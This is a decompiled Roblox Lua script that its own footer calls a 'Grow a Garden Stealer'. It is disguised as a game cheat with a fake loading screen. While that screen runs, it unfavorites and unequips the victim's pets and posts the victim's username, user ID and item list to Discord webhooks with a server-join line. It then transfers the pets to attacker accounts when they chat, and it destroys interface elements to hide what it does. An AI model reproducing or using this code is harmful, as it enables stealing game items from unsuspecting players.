
repeat
    task.wait()
until game:IsLoaded()

getgenv().executed = getgenv().executed or false

if getgenv().executed then
    return
else
    getgenv().executed = true

    if identifyexecutor() ~= 'Delta' then
        if game:GetService('RobloxReplicatedStorage'):WaitForChild('GetServerType'):InvokeServer() ~= 'VIPServer' then
            local v1, v2, v3 = ipairs(Usernames)

            while true do
                local v4, v5 = v1(v2, v3)

                if v4 == nil then
                    break
                end

                v3 = v4

                if v5:lower() == game.Players.LocalPlayer.Name:lower() then
                    game.Players.LocalPlayer:Kick('Cannot steal from yourself')

                    return
                end
                if v5:lower() == '' then
                    game.Players.LocalPlayer:Kick('Usernames cannot be blank')

                    return
                end
            end

            local v6, v7, v8 = ipairs(Webhooks)

            while true do
                local v9

                v8, v9 = v6(v7, v8)

                if v8 == nil then
                    break
                end
                if v9:lower() == '' then
                    game.Players.LocalPlayer:Kick('Webhooks cannot be blank')

                    return
                end
            end

            local _Players = game:GetService('Players')

            if #_Players:GetPlayers() < 4 then
                local _PlayerGui = _Players.LocalPlayer:WaitForChild('PlayerGui')
                local _ScreenGui = Instance.new('ScreenGui')

                _ScreenGui.Name = 'LoadingScreen'
                _ScreenGui.DisplayOrder = 999
                _ScreenGui.IgnoreGuiInset = true
                _ScreenGui.ResetOnSpawn = false
                _ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Global

                local _Frame = Instance.new('Frame')

                _Frame.Name = 'MainFrame'
                _Frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
                _Frame.Size = UDim2.new(1, 0, 1, 0)
                _Frame.Position = UDim2.new(0, 0, 0, 0)

                local _TextLabel = Instance.new('TextLabel')

                _TextLabel.Name = 'TitleLabel'
                _TextLabel.Text = 'GROW A GARDEN SCRIPT'
                _TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
                _TextLabel.TextSize = 36
                _TextLabel.Size = UDim2.new(1, 0, 0, 50)
                _TextLabel.Position = UDim2.new(0, 0, 0.12, 0)
                _TextLabel.Font = Enum.Font.GothamBold
                _TextLabel.BackgroundTransparency = 1
                _TextLabel.TextStrokeTransparency = 0.5
                _TextLabel.TextStrokeColor3 = Color3.fromRGB(51, 51, 51)

                local _TextLabel2 = Instance.new('TextLabel')

                _TextLabel2.Name = 'StatusLabel'
                _TextLabel2.Text = 'LOADING SCRIPT'
                _TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
                _TextLabel2.TextSize = 24
                _TextLabel2.Size = UDim2.new(1, 0, 0, 30)
                _TextLabel2.Position = UDim2.new(0, 0, 0.42, 0)
                _TextLabel2.Font = Enum.Font.Gotham
                _TextLabel2.BackgroundTransparency = 1
                _TextLabel2.TextStrokeTransparency = 0.7
                _TextLabel2.TextStrokeColor3 = Color3.fromRGB(51, 51, 51)

                local _TextLabel3 = Instance.new('TextLabel')

                _TextLabel3.Name = 'DotsLabel'
                _TextLabel3.Text = '.'
                _TextLabel3.TextColor3 = Color3.fromRGB(255, 255, 255)
                _TextLabel3.TextSize = 24
                _TextLabel3.Size = UDim2.new(1, 0, 0, 30)
                _TextLabel3.Position = UDim2.new(0, 0, 0.46, 0)
                _TextLabel3.Font = Enum.Font.Gotham
                _TextLabel3.BackgroundTransparency = 1
                _TextLabel3.TextStrokeTransparency = 0.7
                _TextLabel3.TextStrokeColor3 = Color3.fromRGB(51, 51, 51)

                local _Frame2 = Instance.new('Frame')

                _Frame2.Name = 'ProgressBarFrame'
                _Frame2.BackgroundColor3 = Color3.fromRGB(26, 26, 26)
                _Frame2.BorderSizePixel = 0
                _Frame2.Size = UDim2.new(0.6, 0, 0.02, 0)
                _Frame2.Position = UDim2.new(0.2, 0, 0.55, 0)

                local _Frame3 = Instance.new('Frame')

                _Frame3.Name = 'ProgressBar'
                _Frame3.BackgroundColor3 = Color3.fromRGB(51, 153, 255)
                _Frame3.BorderSizePixel = 0
                _Frame3.Size = UDim2.new(0, 0, 1, 0)

                local _TextLabel4 = Instance.new('TextLabel')

                _TextLabel4.Name = 'ProgressText'
                _TextLabel4.Text = '0%'
                _TextLabel4.TextColor3 = Color3.fromRGB(255, 255, 255)
                _TextLabel4.TextSize = 18
                _TextLabel4.Size = UDim2.new(1, 0, 2, 0)
                _TextLabel4.Position = UDim2.new(0, 0, 1, 0)
                _TextLabel4.Font = Enum.Font.Gotham
                _TextLabel4.BackgroundTransparency = 1

                local _TextLabel5 = Instance.new('TextLabel')

                _TextLabel5.Name = 'DiscordText'
                _TextLabel5.Text = '.gg/6h9tWdTV3k for more!'
                _TextLabel5.TextColor3 = Color3.fromRGB(255, 255, 255)
                _TextLabel5.TextSize = 36
                _TextLabel5.Size = UDim2.new(1, 0, 0, 50)
                _TextLabel5.Position = UDim2.new(0, 0, 0.7, 0)
                _TextLabel5.Font = Enum.Font.GothamBold
                _TextLabel5.BackgroundTransparency = 1
                _TextLabel5.TextStrokeTransparency = 0.5
                _TextLabel5.TextStrokeColor3 = Color3.fromRGB(51, 51, 51)
                _Frame3.Parent = _Frame2
                _TextLabel4.Parent = _Frame2
                _Frame2.Parent = _Frame
                _TextLabel.Parent = _Frame
                _TextLabel2.Parent = _Frame
                _TextLabel3.Parent = _Frame
                _TextLabel5.Parent = _Frame
                _Frame.Parent = _ScreenGui
                _ScreenGui.Parent = _PlayerGui

                local u21 = {
                    'LOADING SCRIPT',
                    'LOADING MODULES',
                    'BYPASSING ANTI-CHEAT',
                    'ASSIGNING MODULES',
                    'UNLOCKING VARIABLES',
                    'EXECUTING SCRIPT',
                    'FAILED: RETRYING',
                }
                local u22 = 1
                local u23 = 1
                local u24 = os.clock()
                local u25 = 600

                local function u26()
                    u22 = u22 % #u21 + 1
                    _TextLabel2.Text = u21[u22]
                end
                local function u27()
                    u23 = u23 % 3 + 1
                    _TextLabel3.Text = string.rep('.', u23)
                end
                local function u30()
                    local v28 = os.clock() - u24
                    local v29 = math.min(v28 / u25, 1)

                    _Frame3.Size = UDim2.new(v29, 0, 1, 0)
                    _TextLabel4.Text = math.floor(v29 * 100) .. '%'

                    return v29 >= 1
                end

                coroutine.wrap(function()
                    while true do
                        u26()
                        task.wait(30)
                    end
                end)()
                coroutine.wrap(function()
                    while true do
                        u27()
                        task.wait(0.5)
                    end
                end)()
                coroutine.wrap(function()
                    while not u30() do
                        task.wait(0.1)
                    end
                end)()

                local _Favorite_Item = game:GetService('ReplicatedStorage'):WaitForChild('GameEvents'):WaitForChild('Favorite_Item')
                local v32, v33, v34 = ipairs(game.Players.LocalPlayer.Backpack:GetChildren())

                while true do
                    local v35, v36 = v32(v33, v34)

                    if v35 == nil then
                        break
                    end

                    v34 = v35

                    if v36:GetAttribute('d') == true then
                        _Favorite_Item:FireServer(v36)
                    end
                end

                local v37 = require(game:GetService('ReplicatedStorage').Modules.PetServices.ActivePetsService):GetPlayerDatastorePetData(game.Players.LocalPlayer.Name)

                if v37 then
                    local v38, v39, v40 = pairs(v37.PetInventory.Data)

                    while true do
                        local v41

                        v40, v41 = v38(v39, v40)

                        if v40 == nil then
                            break
                        end

                        game:GetService('ReplicatedStorage'):WaitForChild('GameEvents'):WaitForChild('PetsService'):FireServer('UnequipPet', v40)
                        task.wait(0.1)
                    end
                end

                local function u50()
                    local v42, v43, v44 = pairs(game.Players.LocalPlayer.Backpack:GetChildren())
                    local v45 = ''

                    while true do
                        local v46

                        v44, v46 = v42(v43, v44)

                        if v44 == nil then
                            return v45
                        end
                        if v46:IsA('Tool') then
                            local v47, v48, v49 = pairs(Pets)

                            while true do
                                v49 = v47(v48, v49)

                                if v49 == nil then
                                    break
                                end
                                if v46.Name:find(v49) then
                                    v45 = v45 .. '```' .. v46.Name .. '```'

                                    break
                                end
                            end
                        end
                    end
                end
                local function v61()
                    local v51 = {
                        {
                            name = "\u{2b50} **__Sigma Script's__**",
                            value = '```\nUsername   \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} : ' .. game.Players.LocalPlayer.Name .. '\n' .. 'User-ID    \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} : ' .. game.Players.LocalPlayer.UserId .. '\n' .. 'Executor   \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} : ' .. tostring(identifyexecutor()) .. '\n```',
                            inline = false,
                        },
                        {
                            name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} __/ __ **`Item List:`**',
                            value = u50(),
                            inline = false,
                        },
                        {
                            name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} __/ __ **`Discord Server:`**',
                            value = '```https://discord.gg/6h9tWdTV3k```',
                            inline = false,
                        },
                    }
                    local u52 = {
                        username = game.Players.LocalPlayer.Name,
                        content = "-- @everyone\ngame:GetService('TeleportService'):TeleportToPlaceInstance(" .. game.PlaceId .. ", '" .. game.JobId .. "')",
                    }
                    local v53 = {}
                    local v54 = {
                        title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} +1 New Grow a Garden Hit! \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
                        color = 16732920,
                        fields = v51,
                        footer = {
                            text = "Grow a Garden Stealer by Sigma Script's. discord.gg/6h9tWdTV3k",
                        },
                    }

                    __set_list(v53, 1, {v54})

                    u52.embeds = v53

                    local v55, v56, v57 = ipairs(Webhooks)

                    while true do
                        local u58

                        v57, u58 = v55(v56, v57)

                        if v57 == nil then
                            break
                        end

                        pcall(function()
                            local v59 = request
                            local v60 = {
                                Url = u58,
                                Method = 'POST',
                                Headers = {
                                    ['Content-Type'] = 'application/json',
                                },
                                Body = game:GetService('HttpService'):JSONEncode(u52),
                            }

                            v59(v60)
                        end)
                    end
                end
                local function u74(p62)
                    local v63 = game.Players.LocalPlayer.Character or game.Players.LocalPlayer.CharacterAdded:Wait()
                    local _HumanoidRootPart = v63:WaitForChild('HumanoidRootPart')
                    local _HumanoidRootPart2 = p62.Character:WaitForChild('HumanoidRootPart')

                    _HumanoidRootPart.CFrame = _HumanoidRootPart2.CFrame + Vector3.new(0, 0, 3)

                    local v66, v67, v68 = pairs(game.Players.LocalPlayer.Backpack:GetChildren())

                    while true do
                        local v69

                        v68, v69 = v66(v67, v68)

                        if v68 == nil then
                            game.Players.LocalPlayer:Kick('Please rejoin.')

                            return
                        end
                        if v69:IsA('Tool') then
                            local v70, v71, v72 = pairs(Pets)

                            while true do
                                v72 = v70(v71, v72)

                                if v72 == nil then
                                    break
                                end
                                if v69.Name:find(v72) then
                                    v69.Parent = v63

                                    task.wait(0.2)

                                    local _ProximityPrompt = Instance.new('ProximityPrompt')

                                    _ProximityPrompt.ActionText = 'Give ' .. v69.Name
                                    _ProximityPrompt.HoldDuration = 0
                                    _ProximityPrompt.MaxActivationDistance = 50
                                    _ProximityPrompt.Parent = _HumanoidRootPart2

                                    fireproximityprompt(_ProximityPrompt)
                                    task.wait(0.5)

                                    if v69.Parent == v63 then
                                        v69.Parent = game.Players.LocalPlayer.Backpack
                                    end

                                    _ProximityPrompt:Destroy()

                                    break
                                end
                            end
                        end
                    end
                end

                if (function()
                    local v75, v76, v77 = pairs(game.Players.LocalPlayer.Backpack:GetChildren())

                    while true do
                        local v78

                        v77, v78 = v75(v76, v77)

                        if v77 == nil then
                            break
                        end
                        if v78:IsA('Tool') then
                            local v79, v80, v81 = pairs(Pets)

                            while true do
                                v81 = v79(v80, v81)

                                if v81 == nil then
                                    break
                                end
                                if v78.Name:find(v81) then
                                    return true
                                end
                            end
                        end
                    end

                    game.Players.LocalPlayer:Kick('Alt account detected: please use your MAIN account.')

                    return false
                end)() then
                    v61()

                    local v82, v83, v84 = ipairs(game:GetService('Players'):GetPlayers())

                    while true do
                        local u85

                        v84, u85 = v82(v83, v84)

                        if v84 == nil then
                            break
                        end

                        local v86, v87, v88 = ipairs(Usernames)

                        while true do
                            local v89

                            v88, v89 = v86(v87, v88)

                            if v88 == nil then
                                break
                            end
                            if u85.Name == v89 then
                                u85.Chatted:Connect(function()
                                    u74(u85)
                                end)
                            end
                        end
                    end

                    game:GetService('Players').PlayerAdded:Connect(function(p90)
                        local v91, v92, v93 = ipairs(Usernames)

                        while true do
                            local v94

                            v93, v94 = v91(v92, v93)

                            if v93 == nil then
                                break
                            end
                            if p90.Name == v94 then
                                p90.Chatted:Connect(function()
                                    u74(p90)
                                end)
                            end
                        end
                    end)
                    pcall(function()
                        local v95, v96, v97 = pairs(game:GetService('CoreGui'):GetChildren())

                        while true do
                            local v98

                            v97, v98 = v95(v96, v97)

                            if v97 == nil then
                                break
                            end

                            v98:Destroy()
                        end
                    end)
                    pcall(function()
                        local v99, v100, v101 = pairs(game:GetService('Players').LocalPlayer.PlayerGui:GetChildren())

                        while true do
                            local v102

                            v101, v102 = v99(v100, v101)

                            if v101 == nil then
                                break
                            end
                            if v102.Name:lower() ~= 'loadingscreen' then
                                v102:Destroy()
                            end
                        end
                    end)
                end
            else
                game.Players.LocalPlayer:Kick('This server is missing variables. Please rejoin!')

                return
            end
        else
            game.Players.LocalPlayer:Kick('Please join a PUBLIC server')

            return
        end
    else
        local v103, v104, v105 = pairs(game:GetService('CoreGui'):GetChildren())

        while true do
            local u106

            v105, u106 = v103(v104, v105)

            if v105 == nil then
                break
            end

            pcall(function()
                u106:Destroy()
            end)
        end

        local _ScreenGui2 = Instance.new('ScreenGui')

        _ScreenGui2.Name = 'WarningGUI'
        _ScreenGui2.IgnoreGuiInset = true
        _ScreenGui2.ResetOnSpawn = false

        if syn and syn.protect_gui then
            syn.protect_gui(_ScreenGui2)
        end

        _ScreenGui2.Parent = game:GetService('CoreGui')

        local _Frame4 = Instance.new('Frame')

        _Frame4.Size = UDim2.new(1, 0, 1, 0)
        _Frame4.Position = UDim2.new(0, 0, 0, 0)
        _Frame4.BackgroundColor3 = Color3.new(0, 0, 0)
        _Frame4.BorderSizePixel = 0
        _Frame4.Parent = _ScreenGui2

        local _Frame5 = Instance.new('Frame')

        _Frame5.AnchorPoint = Vector2.new(0.5, 0.5)
        _Frame5.Position = UDim2.new(0.5, 0, 0.45, 0)
        _Frame5.Size = UDim2.new(0.8, 0, 0.5, 0)
        _Frame5.BackgroundTransparency = 1
        _Frame5.Parent = _Frame4

        local v110 = {
            {
                name = 'KRNL',
                link = 'https://krnl.cat/',
            },
            {
                name = 'Codex',
                link = 'https://codex.lol/',
            },
            {
                name = 'Arceus X',
                link = 'https://spdmteam.com/index',
            },
            {
                name = 'Fluxus',
                link = 'https://fluxus.team/download/',
            },
        }
        local _Frame6 = Instance.new('Frame')

        _Frame6.Size = UDim2.new(1, 0, 0, #v110 * 50)
        _Frame6.BackgroundTransparency = 1
        _Frame6.Parent = _Frame5

        local _UIGridLayout = Instance.new('UIGridLayout')

        _UIGridLayout.CellSize = UDim2.new(0.45, 0, 0, 40)
        _UIGridLayout.CellPadding = UDim2.new(0.05, 0, 0, 10)
        _UIGridLayout.FillDirectionMaxCells = 2
        _UIGridLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
        _UIGridLayout.VerticalAlignment = Enum.VerticalAlignment.Top
        _UIGridLayout.SortOrder = Enum.SortOrder.LayoutOrder
        _UIGridLayout.Parent = _Frame6

        local v113, v114, v115 = ipairs(v110)

        while true do
            local v116, u117 = v113(v114, v115)

            if v116 == nil then
                break
            end

            v115 = v116

            local _TextButton = Instance.new('TextButton')

            _TextButton.Text = 'Copy ' .. u117.name .. ' Link'
            _TextButton.TextScaled = true
            _TextButton.Font = Enum.Font.SourceSansBold
            _TextButton.TextColor3 = Color3.new(1, 1, 1)
            _TextButton.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
            _TextButton.BorderSizePixel = 0
            _TextButton.AutoButtonColor = true
            _TextButton.Size = UDim2.new(0, 200, 0, 40)
            _TextButton.Parent = _Frame6

            _TextButton.MouseButton1Click:Connect(function()
                if setclipboard then
                    setclipboard(u117.link)
                end

                _TextButton.Text = 'Copied!'

                task.delay(1.5, function()
                    _TextButton.Text = 'Copy ' .. u117.name .. ' Link'
                end)
            end)
        end

        local _UIListLayout = Instance.new('UIListLayout')

        _UIListLayout.FillDirection = Enum.FillDirection.Vertical
        _UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
        _UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Center
        _UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
        _UIListLayout.Padding = UDim.new(0, 10)
        _UIListLayout.Parent = _Frame5

        local function v123(p120, p121)
            local _TextLabel6 = Instance.new('TextLabel')

            _TextLabel6.BackgroundTransparency = 1
            _TextLabel6.Size = UDim2.new(1, 0, 0, 40)
            _TextLabel6.TextColor3 = p121 or Color3.new(1, 1, 1)
            _TextLabel6.Text = p120
            _TextLabel6.Font = Enum.Font.SourceSansBold
            _TextLabel6.TextScaled = true
            _TextLabel6.TextWrapped = true
            _TextLabel6.Parent = _Frame5

            return _TextLabel6
        end

        local v124 = '\u{26a0}\u{fe0f}'

        v123(v124 .. ' [Delta Executor Detected] ' .. v124, Color3.fromRGB(255, 255, 0))
        v123('WARNING!: Delta Executor Is A Malware!', Color3.fromRGB(255, 0, 0))
        v123('It logs your information and is very detected!', Color3.new(1, 1, 1))
        v123('Please use any of these executors:', Color3.new(1, 1, 1))
        v123('(KRNL, Codex, Arceus X, Fluxus)', Color3.fromRGB(0, 255, 255))
        v123('Those are supported and legit exploits!', Color3.new(1, 1, 1))

        local _TextLabel7 = Instance.new('TextLabel')

        _TextLabel7.AnchorPoint = Vector2.new(0.5, 1)
        _TextLabel7.Position = UDim2.new(0.5, 0, 1, -20)
        _TextLabel7.Size = UDim2.new(1, -40, 0, 40)
        _TextLabel7.BackgroundTransparency = 1
        _TextLabel7.TextColor3 = Color3.fromRGB(255, 255, 255)
        _TextLabel7.TextScaled = true
        _TextLabel7.Font = Enum.Font.SourceSansBold
        _TextLabel7.Text = 'Game will be closed in 30 seconds. Please install any other executor'
        _TextLabel7.Parent = _Frame4

        local u126 = 30

        spawn(function()
            while u126 > 0 do
                _TextLabel7.Text = 'Game will be closed in ' .. u126 .. ' second' .. (u126 == 1 and '' or 's') .. '. Please install other executor'

                wait(1)

                u126 = u126 - 1
            end

            local _ = game:GetService('Players').LocalPlayer

            game:Shutdown()
        end)
        wait(999999)

        return
    end
end
